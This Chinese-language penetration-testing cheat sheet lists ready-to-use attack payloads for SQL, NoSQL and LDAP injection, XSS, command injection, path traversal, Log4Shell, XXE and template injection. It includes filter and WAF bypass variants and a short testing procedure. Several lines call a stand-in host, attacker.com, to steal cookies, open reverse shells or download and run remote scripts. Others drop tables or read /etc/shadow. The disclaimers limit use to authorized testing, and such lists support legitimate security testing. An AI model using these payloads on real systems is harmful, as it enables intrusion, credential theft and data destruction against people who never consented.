# 安全测试 Payload 大全

> ⚠️ **仅用于自己系统的安全测试，禁止用于攻击他人系统！**

---

## 1. SQL 注入测试

### 登录框测试

| 用户名 | 密码 | 攻击类型 |
|--------|------|----------|
| `admin' --` | 任意 | 注释绕过 |
| `admin'/*` | 任意 | 注释绕过 |
| `' OR '1'='1` | `' OR '1'='1` | 万能密码 |
| `' OR '1'='1' --` | 任意 | 万能密码+注释 |
| `' OR '1'='1' /*` | 任意 | 万能密码+注释 |
| `admin' OR '1'='1` | 任意 | 指定用户绕过 |
| `' OR 1=1 --` | 任意 | 数字型 |
| `' OR 1=1 #` | 任意 | MySQL注释 |
| `') OR ('1'='1` | 任意 | 括号闭合 |
| `')) OR (('1'='1` | 任意 | 双括号闭合 |
| `admin'--` | 任意 | 无空格 |
| `" OR "1"="1` | 任意 | 双引号 |
| `" OR "1"="1" --` | 任意 | 双引号+注释 |
| `1' OR '1'='1` | 任意 | 数字开头 |
| `1 OR 1=1` | 任意 | 纯数字 |
| `' UNION SELECT 1,2,3 --` | 任意 | 联合查询 |

### 搜索框/查询参数测试

```
' OR '1'='1
' OR '1'='1' --
' OR '1'='1' /*
" OR "1"="1
" OR "1"="1" --
1 OR 1=1
1' OR '1'='1
1" OR "1"="1
' UNION SELECT NULL --
' UNION SELECT NULL, NULL --
' UNION SELECT NULL, NULL, NULL --
' UNION SELECT 1,2,3 --
' UNION SELECT username, password FROM users --
'; DROP TABLE users --
'; DELETE FROM users WHERE '1'='1
' AND 1=1 --
' AND 1=2 --
' AND SLEEP(5) --
' AND (SELECT * FROM (SELECT(SLEEP(5)))a) --
1'; WAITFOR DELAY '0:0:5' --
```

### URL 参数测试

```
?id=1 OR 1=1
?id=1' OR '1'='1
?id=1" OR "1"="1
?id=1 UNION SELECT 1,2,3
?id=1; DROP TABLE users
?id=-1 UNION SELECT 1,2,3
?id=1 AND 1=1
?id=1 AND 1=2
?id=1' AND '1'='1
?id=1' AND SLEEP(5) --
?id=1'; EXEC xp_cmdshell('dir') --
```

---

## 2. XSS 跨站脚本测试

### 基础 XSS

| 输入位置 | Payload |
|---------|---------|
| 昵称/用户名 | `<script>alert('XSS')</script>` |
| 搜索框 | `<script>alert(document.cookie)</script>` |
| 评论框 | `<img src=x onerror=alert('XSS')>` |
| URL参数 | `<svg onload=alert('XSS')>` |

### 完整 Payload 列表

```html
<script>alert('XSS')</script>
<script>alert(1)</script>
<script>alert(String.fromCharCode(88,83,83))</script>
<img src=x onerror=alert('XSS')>
<img src=x onerror=alert(1)>
<img src="javascript:alert('XSS')">
<svg onload=alert('XSS')>
<svg/onload=alert('XSS')>
<body onload=alert('XSS')>
<input onfocus=alert('XSS') autofocus>
<marquee onstart=alert('XSS')>
<video><source onerror=alert('XSS')>
<audio src=x onerror=alert('XSS')>
<details open ontoggle=alert('XSS')>
<iframe src="javascript:alert('XSS')">
<a href="javascript:alert('XSS')">点我</a>
<div onmouseover=alert('XSS')>鼠标移过来</div>
" onclick=alert('XSS') "
' onclick=alert('XSS') '
"><script>alert('XSS')</script>
'><script>alert('XSS')</script>
</script><script>alert('XSS')</script>
```

### 绕过过滤

```html
<ScRiPt>alert('XSS')</ScRiPt>
<scr<script>ipt>alert('XSS')</scr</script>ipt>
<script>alert('XSS')</script>
<script>alert(String.fromCharCode(88,83,83))</script>
<img src=x onerror="alert('XSS')">
<img src=x onerror='alert("XSS")'>
<img src=x onerror=alert`XSS`>
<svg/onload=alert('XSS')>
<svg onload=alert&lpar;1&rpar;>
%3Cscript%3Ealert('XSS')%3C/script%3E
```

### Cookie 窃取

```html
<script>new Image().src='http://attacker.com/steal?c='+document.cookie</script>
<img src=x onerror="fetch('http://attacker.com/steal?c='+document.cookie)">
```

---

## 3. 命令注入测试

### Linux 系统

```bash
; ls -la
| ls -la
|| ls -la
&& ls -la
`ls -la`
$(ls -la)
; cat /etc/passwd
| cat /etc/passwd
; whoami
| whoami
; id
| id
; uname -a
; pwd
; ls -la /
; cat /etc/shadow
; nc -e /bin/sh attacker.com 4444
; bash -i >& /dev/tcp/attacker.com/4444 0>&1
; wget http://attacker.com/shell.sh -O /tmp/shell.sh && bash /tmp/shell.sh
```

### Windows 系统

```cmd
& dir
| dir
&& dir
|| dir
; dir
& whoami
| whoami
& net user
& ipconfig
& type C:\Windows\System32\drivers\etc\hosts
& powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/shell.ps1')"
```

---

## 4. 路径穿越测试

### 文件读取

```
../../../etc/passwd
..\..\..\..\windows\system32\drivers\etc\hosts
....//....//....//etc/passwd
..%2F..%2F..%2Fetc/passwd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd
..%252f..%252f..%252fetc/passwd
/etc/passwd
C:\Windows\System32\drivers\etc\hosts
....\/....\/....\/etc/passwd
..;/..;/..;/etc/passwd
```

### 文件上传绕过

```
文件名尝试:
../../../tmp/shell.jsp
..\..\..\..\tmp\shell.jsp
shell.jsp%00.jpg
shell.php.jpg
shell.php;.jpg
shell.php%00
shell.pHp
shell.PhP
shell.php5
shell.phtml
```

---

## 5. Log4j 注入测试 (Log4Shell)

### 基础 Payload

```
${jndi:ldap://attacker.com/a}
${jndi:ldap://attacker.com:1389/a}
${jndi:rmi://attacker.com/a}
${jndi:dns://attacker.com/a}
```

### 绕过 WAF

```
${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://attacker.com/a}
${${lower:j}ndi:${lower:l}dap://attacker.com/a}
${${upper:j}ndi:${upper:l}dap://attacker.com/a}
${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//attacker.com/a}
${jndi:ldap://127.0.0.1#attacker.com/a}
${jndi:ldap://attacker.com/a}
${${lower:${lower:jndi}}:${lower:ldap}://attacker.com/a}
```

### 测试位置

```
用户名: ${jndi:ldap://dnslog.cn/a}
搜索框: ${jndi:ldap://dnslog.cn/a}
User-Agent: ${jndi:ldap://dnslog.cn/a}
X-Forwarded-For: ${jndi:ldap://dnslog.cn/a}
Referer: ${jndi:ldap://dnslog.cn/a}
Cookie: ${jndi:ldap://dnslog.cn/a}
```

---

## 6. NoSQL 注入测试 (MongoDB)

### 认证绕过

```json
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}
{"username": "admin", "password": {"$gt": ""}}
{"username": {"$in": ["admin", "root"]}, "password": {"$gt": ""}}
```

### URL 参数

```
?username[$gt]=&password[$gt]=
?username[$ne]=test&password[$ne]=test
?username[$regex]=.*&password[$regex]=.*
```

---

## 7. LDAP 注入测试

```
*
*)(&
*)(|
admin)(|(password=*
admin)(&)
*)(uid=*))(|(uid=*
```

---

## 8. XXE 注入测试 (XML)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://attacker.com/xxe">
]>
<root>&xxe;</root>
```

---

## 9. SSTI 模板注入测试

### Jinja2 (Python)

```
{{7*7}}
{{config}}
{{config.items()}}
{{self.__class__.__mro__[2].__subclasses__()}}
```

### Freemarker (Java)

```
${7*7}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

### Thymeleaf (Java)

```
${T(java.lang.Runtime).getRuntime().exec('id')}
```

---

## 10. HTTP 头注入

```
X-Forwarded-For: 127.0.0.1' OR '1'='1
X-Forwarded-For: ${jndi:ldap://attacker.com/a}
X-Forwarded-Host: attacker.com
Host: attacker.com
Referer: javascript:alert(1)
User-Agent: <script>alert(1)</script>
Cookie: session='; DROP TABLE users; --
```

---

## 使用说明

### 在线检测工具

1. **DNSLog**: http://dnslog.cn - 检测 Log4j、SSRF
2. **XSS Hunter**: https://xsshunter.com - 检测 XSS
3. **Burp Collaborator**: 检测各种外带

### 测试流程

```
1. 在登录框输入上述 SQL 注入 Payload
2. 观察返回结果:
   - 登录成功 → 有漏洞
   - 报错信息 → 可能有漏洞
   - 正常失败 → 可能安全

3. 对于 Log4j:
   - 在 DNSLog 获取一个域名
   - 把 Payload 中的 attacker.com 换成你的 DNSLog 域名
   - 如果 DNSLog 收到请求 → 有漏洞
```

---

## 免责声明

本文档仅用于：
1. 对自己拥有的系统进行安全测试
2. 已获得授权的渗透测试
3. 安全学习研究

**严禁用于非法攻击！违者后果自负！**

